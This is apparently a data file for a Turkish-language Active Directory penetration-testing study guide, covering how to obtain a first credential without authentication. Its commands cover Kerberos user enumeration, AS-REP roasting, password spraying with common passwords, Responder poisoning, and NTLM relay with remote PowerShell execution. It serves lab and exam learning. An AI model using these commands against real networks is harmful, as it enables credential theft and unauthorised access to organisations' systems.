/* Section 3 — Pre-Auth Credential Access (kimlik yokken ilk cred'i koparma) */
window.GW.push({
  id: "preauth",
  num: 3,
  navTitle: "Pre-Auth Cred Access",
  title: "Pre-Auth Credential Access",
  stage: "cred",
  intro:
    "<p>Bu sahne <strong>elinde geçerli bir kimlik bilgisi yokken</strong> (ya da sadece bir kullanıcı " +
    "listesi varken) ilk cred'i koparmakla ilgili. Dört ana silah var: <b>username enumeration</b> " +
    "(geçerli kullanıcıları Kerberos'un pre-auth cevabından doğrula), <b>AS-REP Roasting</b> " +
    "(<code>DONT_REQ_PREAUTH</code> bayraklı hesapların hash'ini <em>parola olmadan</em> al), " +
    "<b>password spraying</b> (tek yaygın parolayı çok kullanıcıda dene) ve <b>LLMNR/NBT-NS/mDNS " +
    "poisoning + relay</b> (aynı subnet'te ağdan NetNTLMv2 yakala). Bunların hiçbiri geçerli parola " +
    "gerektirmez — hepsi <b>pre-auth</b> yüzeyidir. Amaç: bir sonraki adımda [[enum]] için ilk " +
    "<code>$USER:$PASS</code> ya da bir hash elde etmek.</p>" +
    "<p>Sıra genelde şudur: userlist üret → username enum ile temizle → AS-REP roast (bedava, lockout " +
    "yok) → spray (dikkatli, lockout riski) → subnet'teysen paralelde Responder aç.</p>",
  callouts: [
    { kind: "warn", text: "**LOCKOUT = sınav bitiren hata.** Password spraying'de asla kullanıcı başına birden çok parola deneme. Domain lockout policy'sini önce oku: `nxc smb $DC_IP -u $USER -p $PASS --pass-pol` (ya da `rpcclient` içinde `getdompwinfo`). Genelde eşik 3-5, pencere 30 dk. Bir tur spray → bekle → tekrar. `--continue-on-success` ile ilk isabette durma." },
    { kind: "tip", text: "**AS-REP roast bedavadır, önce onu çalıştır.** Pre-auth gerektirmeyen hesaplarda parola bilmeden `$krb5asrep` hash'i alırsın ve **lockout riski yoktur**. Kırılan parolayı sonra spray/enum'a besle. Detay ve `-request` akışı için [[kerberos]]." },
    { kind: "tip", text: "**Clock skew** Kerberos araçlarını (`kerbrute`, `GetNPUsers`) `KRB_AP_ERR_SKEW` ile patlatır. DC saatine senkronize et: `sudo ntpdate $DC_IP` — bkz. [[recon]]." }
  ],
  tables: [
    {
      title: "Pre-Auth Karar Tablosu — “elimde bu var → şunu yap”",
      headers: ["Elimde ne var", "Ağ konumu", "Teknik", "Çıktı → Sonra"],
      rows: [
        ["Hiçbir şey (sadece userlist üretecek isim/soyisim)", "Uzak", "**Username enum** (kerbrute)", "geçerli userlist → spray/roast"],
        ["Geçerli userlist", "Uzak", "**AS-REP roast** (lockout yok!)", "`$krb5asrep` → `-m 18200`"],
        ["Geçerli userlist + parola politikası", "Uzak", "**Password spray** (dikkatli)", "`$USER:$PASS` → [[enum]]"],
        ["Hiçbir şey ama aynı LAN'dayım", "Aynı subnet", "**Responder / LLMNR poison**", "NetNTLMv2 → `-m 5600`"],
        ["SMB signing kapalı hedefler + poison", "Aynı subnet", "**ntlmrelayx relay**", "relay exec / secretsdump → [[dumping]]"]
      ]
    }
  ],
  techniques: [
    {
      id: "username-enum",
      title: "Username Enumeration (Kerberos pre-auth ile)",
      term: "kerbrute userenum",
      when: "🎯 nmap'te 88/Kerberos açık ve elinde ham bir isim listesi (OSINT, isim-soyisim, LDAP null dump) var; hangilerinin GERÇEK domain hesabı olduğunu doğrulamak/genişletmek istiyorsun. Spray/roast öncesi listeyi temizler.",
      prereq: "🧩 Kimlik GEREKMEZ. Sadece DC'ye 88/TCP erişimi + doğru realm (`$DOMAIN`, BÜYÜK harf duyarlı) + bir aday kullanıcı listesi.",
      commands: [
        { label: "kerbrute", code: "# Kerberos AS-REQ ile geçerli kullanıcıları doğrula (parola denemez → lockout YOK)\n# geçersiz user 'PRINCIPAL UNKNOWN', geçerli user farklı yanıt döner\nkerbrute userenum --dc $DC_IP -d $DOMAIN users.txt\n\n# çıktıyı temiz userlist'e ayıkla\nkerbrute userenum --dc $DC_IP -d $DOMAIN users.txt -o valid_users.txt 2>/dev/null | grep VALID" },
        { label: "Linux", code: "# alternatif: username listesi üretmek için isim-soyisim -> kullanıcı adı desenleri\n# (jsmith, john.smith, j.smith, smithj ...)\nusername-anarchy -i names.txt > users.txt\n\n# LDAP null-session enum'dan gerçek kullanıcı listesi geldiyse doğrudan onu kullan\n# (bkz. [[enum]] — rpcclient enumdomusers / ldapsearch sAMAccountName)" },
        { label: "nmap", code: "# hafif alternatif: NSE ile Kerberos user enum\nsudo nmap -p 88 --script krb5-enum-users \\\n  --script-args krb5-enum-users.realm='$DOMAIN',userdb=users.txt $DC_IP" }
      ],
      output: "📤 `VALID USERNAME:  jsmith@$DOMAIN` satırları. Geçersizler `PRINCIPAL UNKNOWN` ile elenir. Sonuç: parola denemeden doğrulanmış, temiz bir `valid_users.txt`.",
      next: "🔗 Temiz userlist hazır → önce **AS-REP Roasting** (bedava, lockout yok), sonra **Password Spraying**. Kırılan cred ile [[enum]].",
      stuck: "❌ Hepsi geçersiz görünüyorsa realm'i BÜYÜK harf ve doğru domain yazdığından emin ol (`-d $DOMAIN`). `KRB_AP_ERR_SKEW` → clock skew, `sudo ntpdate $DC_IP`. DC FQDN çözülmüyorsa `--dc $DC_IP` yerine hosts'a FQDN ekle ([[recon]]).",
      boxes: ["Sauna", "Support", "Fuse", "Active"],
      deeper: "HackTricks → Kerberos brute-force · ropnop/kerbrute"
    },
    {
      id: "asrep-roast",
      title: "AS-REP Roasting (parola olmadan hash koparma)",
      term: "GetNPUsers / AS-REP",
      when: "🎯 Elinde bir kullanıcı listesi var (userlist'siz de -request ile deneyebilirsin) ve içinde 'Kerberos preauth gerektirme' (`DONT_REQ_PREAUTH`) bayraklı hesap umuyorsun. Böyle bir hesap varsa AS-REP şifreli bloğunu offline kırarsın.",
      prereq: "🧩 Kimlik GEREKMEZ (`-no-pass`). DC 88/TCP + kullanıcı listesi. `-request` ile tek hesabı hedeflersen sadece o ismi bilmen yeter. (Domain cred'in VARSA LDAP'tan bayraklı hesapları otomatik bulabilirsin.)",
      commands: [
        { label: "impacket", code: "# userlist ile — kimlik yok, sadece pre-auth kapalı hesaplar hash döner\nimpacket-GetNPUsers $DOMAIN/ -usersfile users.txt -no-pass -dc-ip $DC_IP -format hashcat -outputfile asrep.hash\n\n# tek hedef hesap (-request ile TGT bloğunu iste)\nimpacket-GetNPUsers $DOMAIN/svc-user -no-pass -request -dc-ip $DC_IP" },
        { label: "impacket", code: "# domain cred'in VARSA: LDAP'tan DONT_REQ_PREAUTH bayraklı TÜM hesapları otomatik topla\nimpacket-GetNPUsers $DOMAIN/$USER:$PASS -request -dc-ip $DC_IP -format hashcat -outputfile asrep.hash" },
        { label: "kerbrute", code: "# kerbrute enum sırasında AS-REP roast'ı da yakalar (pre-auth kapalıysa hash basar)\nkerbrute userenum --dc $DC_IP -d $DOMAIN users.txt" },
        { label: "hashcat", code: "# $krb5asrep$23$... bloğunu offline kır (AS-REP = mod 18200)\nhashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt\n# kırıldıktan sonra doğrula\nnxc smb $DC_IP -u svc-user -p 'CrackedPass!'" }
      ],
      output: "📤 `$krb5asrep$23$svc-user@$DOMAIN:<hash>` formatında bir veya daha çok satır. hashcat `-m 18200` ile parola düşerse `$USER:$PASS` elde edersin. Hiç çıktı yoksa DONT_REQ_PREAUTH hesap yok demektir (normal).",
      next: "🔗 Kırılan cred → [[enum]] (artık authenticated enum + BloodHound) ve Kerberoast için [[kerberos]]. Kırılamayan hash'i saklayıp spray/başka wordlist dene.",
      stuck: "❌ Çıktı boş = pre-auth kapalı hesap yok; bu bir hata değil. `KDC_ERR_C_PRINCIPAL_UNKNOWN` → kullanıcı adı yanlış/yok (önce username-enum). Clock skew → `sudo ntpdate $DC_IP`. `-format hashcat` unutma yoksa hash john formatında gelir (o zaman `-m 18200` yerine john).",
      boxes: ["Sauna", "Support", "Blackfield", "Forest"],
      deeper: "HackTricks → AS-REP Roasting · [[kerberos]]"
    },
    {
      id: "password-spray",
      title: "Password Spraying (tek parola → çok kullanıcı)",
      term: "password spray",
      when: "🎯 Doğrulanmış bir userlist var ve yaygın/tahmin edilebilir bir parola deneyerek en az bir hesabı ele geçirmek istiyorsun. Mantık ters: TEK parolayı TÜM kullanıcılarda dene (kullanıcı başına tek deneme → lockout'tan kaçın).",
      prereq: "🧩 Doğrulanmış `valid_users.txt` + parola politikası bilgisi (lockout eşiği/penceresi). Kimlik gerekmez ama lockout riski YÜKSEK — önce `--pass-pol` oku.",
      commands: [
        { label: "nxc", code: "# önce lockout politikasını oku (KRİTİK — sprayden ÖNCE)\nnxc smb $DC_IP -u users.txt -p '' --pass-pol 2>/dev/null || rpcclient -U '' -N $DC_IP -c getdompwinfo\n\n# tek parola, tüm kullanıcılar, ilk isabette DURMA\nnxc smb $DC_IP -u users.txt -p 'Season2025!' --continue-on-success\n# (+) simgesi = geçerli cred, [-] = geçersiz, STATUS_ACCOUNT_LOCKED_OUT görürsen DUR" },
        { label: "kerbrute", code: "# Kerberos üzerinden spray (SMB'den daha sessiz, badpwdcount'a yansımada dikkat)\nkerbrute passwordspray --dc $DC_IP -d $DOMAIN valid_users.txt 'Season2025!'" },
        { label: "impacket", code: "# yaygın parola desenleri — mevsim+yıl, şirket adı, Welcome1\n# Autumn2024!  Spring2025!  Summer2025!  Winter2024!\n# CompanyName1  CompanyName2025  Welcome1  Password1  Changeme123\n# tek tek dene, her tur arasında lockout penceresi kadar BEKLE\nimpacket-GetNPUsers $DOMAIN/ -no-pass -usersfile valid_users.txt   # paralelde AS-REP" },
        { label: "nxc", code: "# LDAP/WinRM için de aynı cred'i doğrula (SMB signing/host farkı olabilir)\nnxc ldap $DC_IP -u users.txt -p 'Season2025!' --continue-on-success\nnxc winrm $DC_IP -u users.txt -p 'Season2025!' --continue-on-success" }
      ],
      output: "📤 `(+) $DOMAIN\\jsmith:Season2025!` → geçerli cred. nxc'de yeşil `(+)` = login OK, `(Pwn3d!)` = admin. Bir isabet yeter — o hesapla auth enum'a geç.",
      next: "🔗 Geçerli `$USER:$PASS` → [[enum]] (authenticated LDAP/SMB, BloodHound ingest) ve [[kerberos]] (artık Kerberoast yapabilirsin). Admin ise doğrudan [[dumping]].",
      stuck: "❌ `STATUS_ACCOUNT_LOCKED_OUT` → DUR, pencere dolana kadar bekle, eşiği aş(ma). `STATUS_PASSWORD_MUST_CHANGE`/`STATUS_PASSWORD_EXPIRED` aslında GEÇERLİ paroladır (SMB reddeder ama cred doğru — smbpasswd/rpc ile değiştir). Hiç isabet yoksa parola desenini değiştir; badpwdcount'u `nxc ... --users` ile izle.",
      boxes: ["Sauna", "Support", "Active", "Blackfield"],
      deeper: "HackTricks → Password Spraying · TrustedSec spray metodolojisi"
    },
    {
      id: "llmnr-relay",
      title: "LLMNR/NBT-NS/mDNS Poisoning + NTLM Relay",
      term: "Responder + ntlmrelayx",
      when: "🎯 Hedefle AYNI subnet'tesin (assumed-breach internal host / LAN), elinde hiçbir cred yok. Ağdaki isim çözümleme yayınlarını (LLMNR/NBT-NS/mDNS) zehirleyip bir kurbanın NetNTLMv2 hash'ini yakalamak istiyorsun.",
      prereq: "🧩 Kurbanla aynı L2 subnet (broadcast erişimi), `tun0`/`eth0` arayüzü. Relay için ayrıca: hedeflerde SMB signing **kapalı/zorunlu değil** olmalı (bkz. [[recon]] smb-security-mode).",
      commands: [
        { label: "Responder", code: "# 1) yakala modu: LLMNR/NBT-NS/mDNS zehirle, NetNTLMv2 topla\nsudo responder -I tun0 -wv\n# hash'ler /usr/share/responder/logs/ altına ve ekrana düşer\n# NOT: relay yapacaksan SMB ve HTTP sunucularını kapat -> Responder.conf: SMB = Off, HTTP = Off" },
        { label: "hashcat", code: "# yakalanan NetNTLMv2'yi offline kır (NetNTLMv2 = mod 5600)\nhashcat -m 5600 netntlmv2.hash /usr/share/wordlists/rockyou.txt\n# kırılırsa $USER:$PASS -> doğrula\nnxc smb $DC_IP -u victim -p 'CrackedPass!'" },
        { label: "ntlmrelayx", code: "# 2) RELAY modu: hash'i kırmak yerine hedefe canlı yansıt (signing KAPALI hedefler)\n# önce signing kapalı host'ları bul:\nnxc smb 10.10.10.0/24 --gen-relay-list targets.txt\n\n# Responder.conf'ta SMB=Off, HTTP=Off yaptıktan sonra relay'i başlat:\nimpacket-ntlmrelayx -tf targets.txt -smb2support\n# yakalanan auth -> targets'a relay -> otomatik SAM dump" },
        { label: "ntlmrelayx", code: "# relay ile komut çalıştır / SOCKS / secretsdump\nimpacket-ntlmrelayx -tf targets.txt -smb2support -c 'powershell -enc <b64>'   # exec\nimpacket-ntlmrelayx -tf targets.txt -smb2support --no-http-server -socks       # SOCKS oturumu\n# LDAP relay (DC'ye, RBCD/ACL için) — bkz. [[delegation]] / [[acl]]\nimpacket-ntlmrelayx -t ldaps://$DC_IP -smb2support --delegate-access" }
      ],
      output: "📤 Responder: `[SMB] NTLMv2-SSP Hash : victim::$DOMAIN:<hash>` → `-m 5600` ile kırılır. ntlmrelayx: `[*] Authenticating against smb://... SUCCEED` + `[*] Dumping local SAM hashes` → local admin hash'leri düşer.",
      next: "🔗 Kırılan/relay'lenen kimlik → [[dumping]] (secretsdump, relay ile SAM/exec) ve [[enum]]. LDAP'a relay yaptıysan ACL/RBCD için [[acl]] · [[delegation]].",
      stuck: "❌ Relay SUCCEED ama exec yok → hedefte signing ZORUNLU (relay list'i `--gen-relay-list` ile yeniden üret). Responder hash yakalamıyorsa: LLMNR/NBT-NS kapalı olabilir, mDNS dene ya da trafik yok (bekle/tetikle). Relay için Responder'da SMB=Off, HTTP=Off yapmayı UNUTMA yoksa port çakışır. Kendine relay (aynı host) engellidir.",
      boxes: ["Blackfield", "Intelligence", "Cascade"],
      deeper: "HackTricks → Spoofing LLMNR/NBT-NS · ired.team → NTLM relay"
    }
  ],
  tablesAfter: [
    {
      title: "hashcat Mod Referansı (pre-auth cred access)",
      headers: ["Hash tipi", "Nereden", "hashcat -m", "Not"],
      rows: [
        ["AS-REP (`$krb5asrep`)", "GetNPUsers / kerbrute", "**18200**", "pre-auth kapalı hesap, lockout yok"],
        ["Kerberoast (`$krb5tgs`)", "GetUserSPNs (auth gerekir)", "**13100**", "SPN'li hesap → [[kerberos]]"],
        ["NetNTLMv2", "Responder / relay yakala", "**5600**", "ağdan yakalanan challenge/response"],
        ["NTLM (raw)", "SAM/NTDS dump", "**1000**", "secretsdump çıktısı → [[dumping]]"]
      ]
    }
  ]
});
